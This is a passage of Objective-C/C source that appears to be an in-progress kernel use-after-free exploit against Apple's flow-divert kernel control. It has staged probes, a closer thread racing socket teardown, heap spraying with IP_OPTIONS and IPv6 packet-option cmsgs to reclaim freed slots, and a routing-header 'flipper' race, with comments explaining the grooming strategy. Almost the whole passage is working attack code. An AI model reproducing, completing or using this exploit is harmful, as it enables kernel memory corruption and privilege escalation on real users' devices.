    uint32_t aggb = htonl(1u << (group - 1));
    tl += snd_put_tlv(tok + tl, 26 /* AGGREGATE_UNIT */, &aggb, 4);
    errno = 0;
    int tr = setsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tl);
    int te = errno;
    [[ProbeLog shared] log:@"snduaf: %s token(unit0 agg unit%u) ret=%d errno=%d(%s)",
        tag, group, tr, te, strerror(te)];
    if (tr != 0) { close(u); return 0; }
    static uint8_t pay[1024];
    memset(pay, 0x44, sizeof pay);
    errno = 0;
    ssize_t sr = sendto(u, pay, sizeof pay, 0, (struct sockaddr *)dst, sizeof *dst);
    int se = errno;
    [[ProbeLog shared] log:@"snduaf: %s sendto(1024) -> %zd errno=%d(%s)", tag, sr, se, strerror(se)];
    usleep(100000);
    int soerr = -1;
    socklen_t sl = sizeof soerr;
    (void)getsockopt(u, SOL_SOCKET, SO_ERROR, &soerr, &sl);
    uint8_t tb[160];
    socklen_t tgl = sizeof tb;
    errno = 0;
    int tgr = getsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tb, &tgl);
    int tge = errno;
    errno = 0;
    ssize_t vr = sendto(u, pay, 5, 0, (struct sockaddr *)dst, sizeof *dst);
    int ve = errno;
    [[ProbeLog shared] log:@"snduaf: %s after 100ms: SO_ERROR=%d token_get ret=%d errno=%d(%s) sendto(5)->%zd errno=%d(%s)",
        tag, soerr, tgr, tge, strerror(tge), vr, ve, strerror(ve)];
    int ok = (tgr != 0 && vr == 5) ? 1 : 0;
    close(u);
    return ok;
}

// Control test: plain UDP socket with IP_OPTIONS/IP_BOUND_IF (no flow-divert).
static void snd_plain_variant(struct sockaddr_in *dst, const char *tag,
                              int use_options, int use_boundif) {
    int opt_err = 0, sb_err = 0;
    int u = snd_make_udp(dst, use_options, use_boundif, &opt_err, &sb_err);
    if (u < 0) { [[ProbeLog shared] log:@"snduaf: %s socket fail errno=%d", tag, errno]; return; }
    uint8_t payload[16];
    memset(payload, 0x41, sizeof payload);
    errno = 0;
    ssize_t sr = sendto(u, payload, 8, 0, (struct sockaddr *)dst, sizeof *dst);
    int se = errno;
    int soerr = -1;
    socklen_t sl = sizeof soerr;
    (void)getsockopt(u, SOL_SOCKET, SO_ERROR, &soerr, &sl);
    [[ProbeLog shared] log:@"snduaf: %s plain opts=%d bound=%d opt_err=%d sb_err=%d sendto -> %zd errno=%d(%s) soerr=%d",
        tag, use_options, use_boundif, opt_err, sb_err, sr, se, strerror(se), soerr];
    close(u);
}

// One complete flow-divert disable (no race) to validate every step on this device.
static void snd_single_shot(int kfd, uint32_t kunit, struct sockaddr_in *dst,
                            uint32_t token_unit, const char *tag,
                            int use_options, int use_boundif, size_t plen) {
    int opt_err = 0, sb_err = 0;
    int u = snd_make_udp(dst, use_options, use_boundif, &opt_err, &sb_err);
    if (u < 0) {
        [[ProbeLog shared] log:@"snduaf: %s socket() failed errno=%d", tag, errno];
        return;
    }
    uint8_t tok[32];
    size_t tlen = snd_build_token(tok, token_unit);
    errno = 0;
    int tr = setsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tlen);
    int te = errno;
    [[ProbeLog shared] log:@"snduaf: %s opts=%d bound=%d plen=%zu token unit=%#x -> ret=%d errno=%d(%s) [opt_err=%d sb_err=%d]",
        tag, use_options, use_boundif, plen, token_unit, tr, te, strerror(te), opt_err, sb_err];
    if (tr != 0) { close(u); return; }

    static uint8_t payload[16384];
    memset(payload, 0x41, sizeof payload);
    if (plen > sizeof payload) plen = sizeof payload;
    errno = 0;
    ssize_t sr = sendto(u, payload, plen, 0, (struct sockaddr *)dst, sizeof *dst);
    int se = errno;
    [[ProbeLog shared] log:@"snduaf: %s sendto(%zu) -> %zd errno=%d(%s)", tag, plen, sr, se, strerror(se)];
    if (sr <= 0) { close(u); return; }

    uint8_t first[16] = {0};
    int n = -1, type = -1, disc = -1, prc = 0, rerr = 0;
    uint32_t conn_be = 0;
    int got = snd_recv_connect(kfd, &conn_be, 100, first, &n, &type, &disc, &prc, &rerr);
    uint32_t conn_host = ntohl(conn_be);
    [[ProbeLog shared] log:@"snduaf: %s recv_connect got=%d n=%d type=%d disc=%d poll=%d rerr=%d conn_id=%u hdr=%02x%02x%02x%02x %02x%02x%02x%02x",
        tag, got, n, type, disc, prc, rerr, conn_host,
        first[0], first[1], first[2], first[3], first[4], first[5], first[6], first[7]];
    if (!got) { close(u); return; }

    uint8_t result[128];
    size_t rlen = snd_build_result(result, sizeof result, conn_be, 0, 1);
    errno = 0;
    ssize_t kr = send(kfd, result, rlen, 0);
    int ke = errno;
    [[ProbeLog shared] log:@"snduaf: %s send(kctl CONNECT_RESULT err=1 len=%zu) -> %zd errno=%d(%s)",
        tag, rlen, kr, ke, strerror(ke)];

    // pending so_error (clears it), and whether the socket is still diverted
    int soerr = -1;
    socklen_t sl = sizeof soerr;
    int ger = getsockopt(u, SOL_SOCKET, SO_ERROR, &soerr, &sl);
    [[ProbeLog shared] log:@"snduaf: %s SO_ERROR ret=%d soerr=%d(%s)", tag, ger, soerr,
        (soerr >= 0 && soerr < 200) ? strerror(soerr) : "?"];
    uint8_t tbuf[160];
    socklen_t tl = sizeof tbuf;
    errno = 0;
    int tgr = getsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tbuf, &tl);
    int tge = errno;
    [[ProbeLog shared] log:@"snduaf: %s token_get ret=%d errno=%d(%s) len=%u (ret==0 => still diverted)",
        tag, tgr, tge, strerror(tge), (unsigned)tl];

    // If flow_divert_disable succeeded, so_proto is UDP again and a small sendto works.
    errno = 0;
    ssize_t vr = sendto(u, payload, 5, 0, (struct sockaddr *)dst, sizeof *dst);
    int ve = errno;
    [[ProbeLog shared] log:@"snduaf: %s post-disable sendto(5) -> %zd errno=%d(%s) %s",
        tag, vr, ve, strerror(ve), (vr == 5) ? "(disable OK)" : "(disable may have failed / detached)"];
    int drained = snd_drain_kfd(kfd);
    if (drained > 0) {
        [[ProbeLog shared] log:@"snduaf: %s drained %d extra kctl packets", tag, drained];
    }

    close(u);
}

// ---------------------------------------------------------------------------
// Race threads
// ---------------------------------------------------------------------------
static atomic_int g_closer_req;
static atomic_int g_closer_done;
static atomic_int g_closer_fd;
static atomic_uint_fast64_t g_closer_delay_ns;
static atomic_uint_fast64_t g_sig_ns;
static atomic_int g_closer_errno;
static atomic_uint_fast64_t g_c0_ns;
static atomic_uint_fast64_t g_c1_ns;
static atomic_int g_closer_stop;
/* Optional post-close reclaim spray (ProbeSndReclaim): after close() returns,
 * this same thread immediately calls setsockopt(IP_OPTIONS, 40 bytes) on a
 * pool of pre-created UDP sockets. Each setsockopt does MGET(MT_HEADER) before
 * freeing the old options, so the first MGET on this CPU should pop the just
 * freed inp_options mbuf from the per-CPU mcache. */
#ifndef IPV6_TCLASS
#define IPV6_TCLASS 36
#endif
#ifndef IPV6_PKTINFO
#define IPV6_PKTINFO 46
#endif
#ifndef IPV6_RECVRTHDR
#define IPV6_RECVRTHDR 38
#endif
#ifndef IPV6_RECVHOPOPTS
#define IPV6_RECVHOPOPTS 39
#endif
#define SND_IPV6_HOPOPTS 49
#define SND_IPV6_RTHDR 51
#ifndef SND_IPV6_2292PKTOPTIONS
#define SND_IPV6_2292PKTOPTIONS 25
#endif
#define SND_POOL_N 16
static int g_pool_fds[SND_POOL_N];
static atomic_int g_pool_n;
static atomic_int g_spray_mode;
static uint8_t g_spray_opts[40];
static atomic_int g_spray_ok;
static atomic_uint_fast64_t g_c2_ns;
/* IPv6 single-syscall spray for smode==2: one IPV6_2292PKTOPTIONS setsockopt
 * carries cmsgs TCLASS=(100+pool fd) + PKTINFO(::1, ifindex 0) + RTHDR(type0,
 * segleft=1, ::1). ip6_pcbopts() allocates struct ip6_pktopts and
 * ip6_setpktopts() fills all fields in the same syscall. The per-fd TCLASS lets
 * the receiver tell which pool socket's opt reclaimed the victim slot. */
#define SND_SPRAY_TC_BASE 100
static uint8_t g_spray6_ctl[256];
static uint8_t g_spray6_ctl_north[256]; /* same TCLASS+PKTINFO cmsgs, NO RTHDR */
static uint8_t g_spray6_tc_off;
static socklen_t g_spray6_ctl_len;
static socklen_t g_spray6_ctl_north_len;
static atomic_int g_spray6_ok;
static uint8_t g_flip_rth[24];
/* RTHDR flip race: closer sets g_flip_req=seq right after the pool spray; the
 * flipper thread toggles the pool opt's ip6po_rthdr NULL<->non-NULL until main
 * sets g_flip_stop=seq at the end of the round. Toggling goes through
 * IPV6_2292PKTOPTIONS with/without an RTHDR cmsg (ip6_pcbopts reuses the same
 * ip6_pktopts allocation in place; setsockopt(IPV6_RTHDR,NULL,0) fails with
 * EMSGSIZE because soopt_getm rejects valsize<=0). Goal: provider reads
 * rthdr==NULL at MAKE_EXTHDR (no exthdrs, no EINVAL drop) and rthdr!=NULL at
 * the route check (ro=&opt->ip6po_route, embedded route + ROUTE_RELEASE race). */
static atomic_int g_flip_req;
static atomic_int g_flip_stop;
static atomic_int g_flip_quiesce;
static atomic_int g_flip_winner_fd; /* -1 until a delivered HIT tells the pool fd */

static int snd_build_spray6_ctl(void) {
    size_t need = CMSG_SPACE(sizeof(int)) + CMSG_SPACE(sizeof(struct in6_pktinfo)) +
                  CMSG_SPACE(24);
    if (need > sizeof g_spray6_ctl) return -1;
    memset(g_spray6_ctl, 0, sizeof g_spray6_ctl);
    int tc = SND_SPRAY_TC_BASE;
    struct in6_pktinfo pi;
    memset(&pi, 0, sizeof pi);
    pi.ipi6_addr = in6addr_loopback;
    pi.ipi6_ifindex = 0;
    uint8_t rth[24];
    memset(rth, 0, sizeof rth);
    rth[0] = 0;   /* nxt (rewritten when chained) */
    rth[1] = 2;   /* ip6r_len: (2+1)<<3 = 24 bytes */
    rth[2] = 0;   /* type 0 */
    rth[3] = 1;   /* segleft: len/2 == segleft */
    memcpy(rth + 8, &in6addr_loopback, 16);
    size_t o = 0;
    struct cmsghdr *cm = (struct cmsghdr *)(void *)(g_spray6_ctl + o);
    cm->cmsg_len = CMSG_LEN(sizeof(int));
    cm->cmsg_level = IPPROTO_IPV6;
    cm->cmsg_type = IPV6_TCLASS;
    memcpy(CMSG_DATA(cm), &tc, sizeof(int));
    g_spray6_tc_off = (uint8_t)((const uint8_t *)CMSG_DATA(cm) - g_spray6_ctl);
    o += CMSG_SPACE(sizeof(int));
    cm = (struct cmsghdr *)(void *)(g_spray6_ctl + o);
    cm->cmsg_len = CMSG_LEN(sizeof(struct in6_pktinfo));
    cm->cmsg_level = IPPROTO_IPV6;
    cm->cmsg_type = IPV6_PKTINFO;
    memcpy(CMSG_DATA(cm), &pi, sizeof pi);
    o += CMSG_SPACE(sizeof(struct in6_pktinfo));
    /* North variant: TCLASS + PKTINFO only; no RTHDR -> ip6_initpktopts()
     * zeroes ip6po_rthdr and ip6_clearpktopts() ROUTE_RELEASEs ip6po_route. */
    memcpy(g_spray6_ctl_north, g_spray6_ctl, o);
    g_spray6_ctl_north_len = (socklen_t)o;
    cm = (struct cmsghdr *)(void *)(g_spray6_ctl + o);
    cm->cmsg_len = CMSG_LEN(24);
    cm->cmsg_level = IPPROTO_IPV6;
    cm->cmsg_type = SND_IPV6_RTHDR;
    memcpy(CMSG_DATA(cm), rth, 24);
    memcpy(g_flip_rth, rth, sizeof g_flip_rth);
    o += CMSG_SPACE(24);
    g_spray6_ctl_len = (socklen_t)o;
    return 0;
}

static void *snd_flipper_thread(void *arg) {
    (void)arg;
#if defined(__APPLE__)
    pthread_set_qos_class_self_np(QOS_CLASS_USER_INTERACTIVE, 0);
#endif
    int seen = 0;
    int flip_logged_once = 0;
    for (;;) {
        int req;
        for (;;) {
            req = atomic_load_explicit(&g_flip_req, memory_order_acquire);
            if (req != seen) break;
            if (atomic_load_explicit(&g_closer_stop, memory_order_relaxed)) return NULL;
            snd_pause();
        }
        seen = req;
        int pass = 0;
        int *tcn = (int *)(void *)(g_spray6_ctl_north + g_spray6_tc_off);
        int *tcr = (int *)(void *)(g_spray6_ctl + g_spray6_tc_off);
        while (atomic_load_explicit(&g_flip_stop, memory_order_acquire) != req) {
            int n = atomic_load_explicit(&g_pool_n, memory_order_relaxed);
            if (n > SND_POOL_N) n = SND_POOL_N;
            int winner = atomic_load_explicit(&g_flip_winner_fd, memory_order_relaxed);
            if (winner >= 0 && winner < n && (pass & 3) != 3) {
                /* 3 of 4 passes: tight in-place clear/set toggle on the pool fd
                 * whose TCLASS was observed in a delivered record1. Clearing
                 * goes through IPV6_2292PKTOPTIONS with a ctl buffer WITHOUT
                 * the RTHDR cmsg: ip6_pcbopts() reuses the same ip6_pktopts
                 * allocation, clears rthdr (NULL) and ROUTE_RELEASEs the
                 * embedded route; the following call with RTHDR re-sets it. */
                int fd = g_pool_fds[winner];
                if (fd >= 0) {
                    int tcv = SND_SPRAY_TC_BASE + winner;
                    *tcn = tcv;
                    *tcr = tcv;
                    for (int k = 0; k < 3; k++) {
                        errno = 0;
                        int r0 = setsockopt(fd, IPPROTO_IPV6, SND_IPV6_2292PKTOPTIONS,
                                            g_spray6_ctl_north, g_spray6_ctl_north_len);
                        int e0 = (r0 == 0) ? 0 : errno;
                        errno = 0;
                        int r1 = setsockopt(fd, IPPROTO_IPV6, SND_IPV6_2292PKTOPTIONS,
                                            g_spray6_ctl, g_spray6_ctl_len);
                        int e1 = (r1 == 0) ? 0 : errno;
                        if (!flip_logged_once) {
                            flip_logged_once = 1;
                            [[ProbeLog shared] log:@"snduafR6: flipper focus fd=%d north_ret=%d errno=%d rth_ret=%d errno=%d",
                                winner, r0, e0, r1, e1];
                        }
                        if (atomic_load_explicit(&g_flip_stop, memory_order_acquire) == req) break;
                    }
                }
            } else {
                /* Discovery / fallback: clear all pool fds, then set all.
                 * Every pool opt is NULL (rthdr) during the clear->set window. */
                int rc0 = 0, re0 = 0, rs0 = 0, se0 = 0;
                for (int i = 0; i < n; i++) {
                    int fd = g_pool_fds[i];
                    if (fd >= 0) {
                        *tcn = SND_SPRAY_TC_BASE + i;
                        errno = 0;
                        int r = setsockopt(fd, IPPROTO_IPV6, SND_IPV6_2292PKTOPTIONS,
                                           g_spray6_ctl_north, g_spray6_ctl_north_len);
                        if (i == 0) { rc0 = r; re0 = (r == 0) ? 0 : errno; }
                    }
                }
                for (int i = 0; i < n; i++) {
                    int fd = g_pool_fds[i];
                    if (fd >= 0) {
                        *tcr = SND_SPRAY_TC_BASE + i;
                        errno = 0;
                        int r = setsockopt(fd, IPPROTO_IPV6, SND_IPV6_2292PKTOPTIONS,
                                           g_spray6_ctl, g_spray6_ctl_len);
                        if (i == 0) { rs0 = r; se0 = (r == 0) ? 0 : errno; }
                    }
                }
                if (!flip_logged_once) {
                    flip_logged_once = 1;
                    [[ProbeLog shared] log:@"snduafR6: flipper sweep fd0 north_ret=%d errno=%d rth_ret=%d errno=%d n=%d",
                        rc0, re0, rs0, se0, n];
                }
            }
            pass++;
        }
        atomic_store_explicit(&g_flip_quiesce, req, memory_order_release);
    }
}

static void *snd_closer_thread(void *arg) {
    (void)arg;
#if defined(__APPLE__)
    pthread_set_qos_class_self_np(QOS_CLASS_USER_INTERACTIVE, 0);
#endif
    int seen = 0;
    for (;;) {
        int req;
        for (;;) {
            req = atomic_load_explicit(&g_closer_req, memory_order_acquire);
            if (req != seen) break;
            if (atomic_load_explicit(&g_closer_stop, memory_order_relaxed)) return NULL;
            snd_pause();
        }
        seen = req;
        int fd = atomic_load_explicit(&g_closer_fd, memory_order_relaxed);
        uint64_t delay = atomic_load_explicit(&g_closer_delay_ns, memory_order_relaxed);
        uint64_t sig = atomic_load_explicit(&g_sig_ns, memory_order_relaxed);
        uint64_t target = sig + delay;
        while ((int64_t)(snd_now_ns() - target) < 0) {
            snd_pause();
        }
        atomic_store_explicit(&g_c0_ns, snd_now_ns(), memory_order_relaxed);
        errno = 0;
        int r = close(fd);
        int e = (r == 0) ? 0 : errno;
        atomic_store_explicit(&g_closer_errno, e, memory_order_relaxed);
        atomic_store_explicit(&g_c1_ns, snd_now_ns(), memory_order_relaxed);
        int smode = atomic_load_explicit(&g_spray_mode, memory_order_relaxed);
        if (smode) {
            int n = atomic_load_explicit(&g_pool_n, memory_order_relaxed);
            if (n > SND_POOL_N) n = SND_POOL_N;
            int ok = 0;
            if (smode == 2) {
                /* IPv6 pool: one IPV6_2292PKTOPTIONS cmsg-buffer setsockopt
                 * allocates struct ip6_pktopts via ip6_pcbopts and fills
                 * TCLASS=(100+fd) + PKTINFO + RTHDR in the same syscall. Pool
                 * sockets must be reset to in6p_outputopts==NULL before each
                 * round (see snd_pool6_reset). */
                if (atomic_load_explicit(&g_spray6_ok, memory_order_relaxed)) {
                    int *tcp = (int *)(void *)(g_spray6_ctl + g_spray6_tc_off);
                    for (int i = 0; i < n; i++) {
                        int pfd = g_pool_fds[i];
                        if (pfd < 0) continue;
                        *tcp = SND_SPRAY_TC_BASE + i;
                        if (setsockopt(pfd, IPPROTO_IPV6, SND_IPV6_2292PKTOPTIONS,
                                       g_spray6_ctl, g_spray6_ctl_len) == 0) {
                            ok++;
                        }
                    }
                } else {
                    for (int i = 0; i < n; i++) {
                        int pfd = g_pool_fds[i];
                        int tcv = SND_SPRAY_TC_BASE + i;
                        if (pfd >= 0 &&
                            setsockopt(pfd, IPPROTO_IPV6, IPV6_TCLASS, &tcv, (socklen_t)sizeof tcv) == 0) {
                            ok++;
                        }
                    }
                }
            } else {
                for (int i = 0; i < n; i++) {
                    int pfd = g_pool_fds[i];
                    if (pfd >= 0 &&
                        setsockopt(pfd, IPPROTO_IP, IP_OPTIONS, g_spray_opts, (socklen_t)sizeof g_spray_opts) == 0) {
                        ok++;
                    }
                }
            }
            atomic_store_explicit(&g_spray_ok, ok, memory_order_relaxed);
            atomic_store_explicit(&g_c2_ns, snd_now_ns(), memory_order_relaxed);
            if (smode == 2) {
                /* Wake the RTHDR flipper thread now that the pool opts exist. */
                atomic_store_explicit(&g_flip_req, req, memory_order_release);
            }
        }
        atomic_store_explicit(&g_closer_done, req, memory_order_release);
    }
}

#define SND_NBUCKET 16
#define SND_NBUCKET2 128
struct snd_bstat {
    uint64_t n, early, inside, late, send_err, close_err;
    uint64_t cb[5]; /* close duration buckets: <10, 10-30, 30-100, 100-300, >=300 us */
    uint64_t sum_send_us, sum_close_us;
};

static int snd_cbucket(double us) {
    if (us < 10.0) return 0;
    if (us < 30.0) return 1;
    if (us < 100.0) return 2;
    if (us < 300.0) return 3;
    return 4;
}

void ProbeSndUAF(void) {
    [[ProbeLog shared] log:@"snduaf: start"];
    snd_write_last(@"snduaf: begin");

    int ie = 0;
    uint32_t fd_id = snd_resolve("com.apple.flow-divert", &ie);
    [[ProbeLog shared] log:@"snduaf: resolve flow-divert id=%u errno=%d", fd_id, ie];
    if (!fd_id) return;

    uint32_t kunit = 0;
    int ce = 0;
    int kfd = snd_connect_unit(fd_id, SND_FD_SENTINEL, &kunit, &ce);
    [[ProbeLog shared] log:@"snduaf: kctl connect sentinel -> %s fd=%d unit=%u errno=%d(%s)",
        kfd >= 0 ? "OK" : "FAIL", kfd, kunit, ce, strerror(ce)];
    if (kfd < 0) return;
    snd_send_group_init(kfd, "init");

    // Destination reachability test (plain UDP socket)
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof dst);
    dst.sin_len = sizeof dst;
    dst.sin_family = AF_INET;
    dst.sin_port = htons(SND_DEFAULT_PORT);
    dst.sin_addr.s_addr = inet_addr(SND_TEST_DEST);
    {
        int tf = socket(AF_INET, SOCK_DGRAM, 0);
        uint8_t b[8] = {0};
        errno = 0;
        ssize_t r1 = sendto(tf, b, sizeof b, 0, (struct sockaddr *)&dst, sizeof dst);
        int e1 = errno;
        [[ProbeLog shared] log:@"snduaf: plain UDP sendto(%s:%d) -> %zd errno=%d(%s)",
            SND_TEST_DEST, SND_DEFAULT_PORT, r1, e1, strerror(e1)];
        if (r1 < 0) {
            memset(&dst, 0, sizeof dst);
            dst.sin_len = sizeof dst;
            dst.sin_family = AF_INET;
            dst.sin_port = htons(9);
            dst.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
            errno = 0;
            ssize_t r2 = sendto(tf, b, sizeof b, 0, (struct sockaddr *)&dst, sizeof dst);
            int e2 = errno;
            [[ProbeLog shared] log:@"snduaf: plain UDP sendto(127.0.0.1:9) -> %zd errno=%d(%s)",
                r2, e2, strerror(e2)];
        }
        close(tf);
    }
    g_snd_ifindex = snd_find_ifindex(&dst, g_snd_ifname, sizeof g_snd_ifname);
    [[ProbeLog shared] log:@"snduaf: route ifindex=%d name=\"%s\"", g_snd_ifindex, g_snd_ifname];

    // Stage P: unprivileged IP_IPSEC_POLICY reachability (inp->inp_sp != NULL)
    int ipsec_mask = snd_ipsec_policy_probe(&dst);

    // Stage P3 / K: is the socket-policy lookup path actually active
    // (ipsec_nonoffload_policy_count > 0)? Can PF_KEY add an SPD policy?
    int req_pre = snd_ipsec_require_test(&dst, "P3-pre");
    int spd_ok = snd_pfkey_spdadd_test(&dst);
    int req_post = snd_ipsec_require_test(&dst, "P3-post");
    int ipsec_path_active = (req_pre < 0) || (req_post < 0);
    [[ProbeLog shared] log:@"snduaf: P3 req_pre=%d spd_ok=%d req_post=%d ipsec_path_active=%d (sendto<0 => socket policy consulted)",
        req_pre, spd_ok, req_post, ipsec_path_active];
    snd_write_last([NSString stringWithFormat:@"snduaf: P3 req_pre=%d spd_ok=%d req_post=%d active=%d",
        req_pre, spd_ok, req_post, ipsec_path_active]);
    if (!ipsec_path_active) {
        [[ProbeLog shared] log:@"snduaf: ipsec socket-policy lookup inactive (ipsec_nonoffload_policy_count==0); skip Stage E race"];
        snd_write_last(@"snduaf: skip Stage E (ipsec lookup inactive)");
        close(kfd);
        return;
    }

    // Stage A: isolate which socket options break flow_divert_disable
    snd_plain_variant(&dst, "ctl0", 0, 0);
    snd_plain_variant(&dst, "ctl1", 1, 0);
    snd_plain_variant(&dst, "ctl2", 0, 1);
    snd_plain_variant(&dst, "ctl3", 1, 1);
    snd_single_shot(kfd, kunit, &dst, SND_FD_SENTINEL, "A0", 0, 0, 1024);
    snd_single_shot(kfd, kunit, &dst, SND_FD_SENTINEL, "A1", 1, 0, 1024);
    snd_single_shot(kfd, kunit, &dst, SND_FD_SENTINEL, "A2", 0, 1, 1024);
    snd_single_shot(kfd, kunit, &dst, SND_FD_SENTINEL, "A3", 1, 1, 8192);

    // Stage B: are any out-of-process flow-divert groups (units 1..30) alive?
    uint32_t found_units[30];
    int found_n = 0;
    for (uint32_t unit = 1; unit < 31; unit++) {
        int su = socket(AF_INET, SOCK_DGRAM, 0);
        if (su < 0) break;
        uint8_t tok[64];
        size_t tl = 0;
        uint32_t zero = 0;
        tl += snd_put_tlv(tok + tl, SND_TLV_CTL_UNIT, &zero, 4);
        uint32_t aggb = htonl(1u << (unit - 1));
        tl += snd_put_tlv(tok + tl, 26 /* AGGREGATE_UNIT */, &aggb, 4);
        errno = 0;
        int r = setsockopt(su, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tl);
        int e = errno;
        if (r == 0 && found_n < 30) found_units[found_n++] = unit;
        if (found_n <= 8 && (r == 0 || e != EINVAL)) {
            [[ProbeLog shared] log:@"snduaf: group scan unit=%u -> ret=%d errno=%d(%s)", unit, r, e, strerror(e)];
        }
        close(su);
    }
    [[ProbeLog shared] log:@"snduaf: group scan done found=%d first=%d", found_n, found_n ? (int)found_units[0] : 0];

    // Stage C: find a reactive out-of-process group: attach via token CTL_UNIT=0
    // + AGGREGATE_UNIT bit (=> fd_cb->policy_control_unit == 0), buffer data and
    // let that group's provider reject the CONNECT; rejection reaches
    // flow_divert_disable() in the provider's kctl-send context.
    uint32_t reactive_unit = 0;
    static uint8_t cpay[4096];
    memset(cpay, 0x43, sizeof cpay);
    for (int fi = 0; fi < found_n; fi++) {
        uint32_t g = found_units[fi];
        int opt_err = 0, sb_err = 0;
        int su = snd_make_udp(&dst, 1, 1, &opt_err, &sb_err);
        if (su < 0) break;
        uint8_t tok[64];
        size_t tl = 0;
        uint32_t zero = 0;
        tl += snd_put_tlv(tok + tl, SND_TLV_CTL_UNIT, &zero, 4);
        uint32_t aggb = htonl(1u << (g - 1));
        tl += snd_put_tlv(tok + tl, 26, &aggb, 4);
        errno = 0;
        int r = setsockopt(su, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tl);
        int e = errno;
        [[ProbeLog shared] log:@"snduaf: C%d group=%u token(set unit0 agg bit) ret=%d errno=%d(%s)", fi, g, r, e, strerror(e)];
        if (r == 0) {
            errno = 0;
            ssize_t cs = sendto(su, cpay, 1024, 0, (struct sockaddr *)&dst, sizeof dst);
            int ce2 = errno;
            [[ProbeLog shared] log:@"snduaf: C%d sendto(1024) -> %zd errno=%d(%s)", fi, cs, ce2, strerror(ce2)];
            usleep(100000);
            int soerr = -1; socklen_t sl = sizeof soerr;
            (void)getsockopt(su, SOL_SOCKET, SO_ERROR, &soerr, &sl);
            uint8_t tb[160]; socklen_t tgl = sizeof tb;
            errno = 0;
            int tgr = getsockopt(su, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tb, &tgl);
            int tge = errno;
            errno = 0;
            ssize_t c3 = sendto(su, cpay, 5, 0, (struct sockaddr *)&dst, sizeof dst);
            int ce3 = errno;
            [[ProbeLog shared] log:@"snduaf: C%d after 100ms: SO_ERROR=%d token_get ret=%d errno=%d(%s) sendto(5)->%zd errno=%d(%s)",
                fi, soerr, tgr, tge, strerror(tge), c3, ce3, strerror(ce3)];
            if (tgr != 0 && c3 == 5) reactive_unit = g;
        }
        close(su);
    }
    [[ProbeLog shared] log:@"snduaf: reactive_unit=%u", reactive_unit];
    if (reactive_unit == 0) {
        [[ProbeLog shared] log:@"snduaf: no reactive out-of-process flow-divert group; cannot reach flow_divert_disable, stop"];
        close(kfd);
        return;
    }

    // Stage P2: single-shot disable with IP_IPSEC_POLICY (no race, no IP_OPTIONS)
    int p2_entrust_ok = 0, p2_ipsec_ok = 0;
    if (ipsec_mask & (1 << SND_IPSEC_KIND_ENTRUST)) {
        p2_entrust_ok = snd_group_single_shot(&dst, reactive_unit, SND_IPSEC_KIND_ENTRUST, "P2-entrust");
    }
    if (ipsec_mask & (1 << SND_IPSEC_KIND_IPSEC)) {
        p2_ipsec_ok = snd_group_single_shot(&dst, reactive_unit, SND_IPSEC_KIND_IPSEC, "P2-ipsec");
    }
    [[ProbeLog shared] log:@"snduaf: P2 result entrust_ok=%d ipsec_ok=%d", p2_entrust_ok, p2_ipsec_ok];

    // Stage E policy choice: prefer IPSEC if P2 was clean (refcnt++ on currsp /
    // req traversal), else ENTRUST (still reaches ipsec4_setspidx_inpcb writes).
    int race_ipsec_kind = -1;
    if ((ipsec_mask & (1 << SND_IPSEC_KIND_IPSEC)) && p2_ipsec_ok) race_ipsec_kind = SND_IPSEC_KIND_IPSEC;
    else if ((ipsec_mask & (1 << SND_IPSEC_KIND_ENTRUST)) && p2_entrust_ok) race_ipsec_kind = SND_IPSEC_KIND_ENTRUST;
    else if (ipsec_mask & (1 << SND_IPSEC_KIND_IPSEC)) race_ipsec_kind = SND_IPSEC_KIND_IPSEC;
    else if (ipsec_mask & (1 << SND_IPSEC_KIND_ENTRUST)) race_ipsec_kind = SND_IPSEC_KIND_ENTRUST;
    [[ProbeLog shared] log:@"snduaf: ipsec_mask=%d race_ipsec_kind=%s",
        ipsec_mask, (race_ipsec_kind >= 0) ? snd_ipsec_kind_name(race_ipsec_kind) : "none"];
    if (race_ipsec_kind < 0) {
        [[ProbeLog shared] log:@"snduaf: IP_IPSEC_POLICY not permitted; skip ipsec inp_sp race"];
        snd_write_last(@"snduaf: skip ipsec race (policy not permitted)");
        close(kfd);
        return;
    }

    // Stage D: calibrate. After sendto() (CONNECT enqueued to provider) spin on
    // getsockopt(SO_FLOW_DIVERT_TOKEN) until it fails (SOF_FLOW_DIVERT cleared at
    // the start of flow_divert_disable). That timestamp approximates the moment
    // the provider thread holds/releases the socket lock during disable.
    static uint8_t rpay[2048];
    memset(rpay, 0x41, sizeof rpay);
    uint64_t flip_min = ~0ull, flip_max = 0, flip_sum = 0;
    int flip_n = 0;
    for (int i = 0; i < 16; i++) {
        int u = snd_make_udp(&dst, 1, 1, NULL, NULL);
        if (u < 0) break;
        uint8_t tok[64];
        size_t tl = 0;
        uint32_t zero = 0;
        tl += snd_put_tlv(tok + tl, SND_TLV_CTL_UNIT, &zero, 4);
        uint32_t aggb = htonl(1u << (reactive_unit - 1));
        tl += snd_put_tlv(tok + tl, 26, &aggb, 4);
        if (setsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tok, (socklen_t)tl) != 0) {
            close(u);
            continue;
        }
        uint64_t ts = snd_now_ns();
        ssize_t s1 = sendto(u, rpay, 1024, 0, (struct sockaddr *)&dst, sizeof dst);
        ssize_t s2 = (s1 == 1024) ? sendto(u, rpay, 1024, 0, (struct sockaddr *)&dst, sizeof dst) : -1;
        uint64_t te = snd_now_ns();
        if (s1 != 1024 || s2 != 1024) {
            [[ProbeLog shared] log:@"snduaf: calib %d sendto fail s1=%zd s2=%zd errno=%d", i, s1, s2, errno];
            close(u);
            continue;
        }
        uint64_t flip_t = 0;
        for (;;) {
            uint8_t tb[160];
            socklen_t tgl = sizeof tb;
            errno = 0;
            int r = getsockopt(u, SOL_SOCKET, SND_SO_FLOW_DIVERT_TOKEN, tb, &tgl);
            if (r != 0) { flip_t = snd_now_ns(); break; }
            if (snd_now_ns() - te > 3000000ull) break; /* 3 ms */
            for (int z = 0; z < 200; z++) snd_pause();
        }
        if (flip_t) {
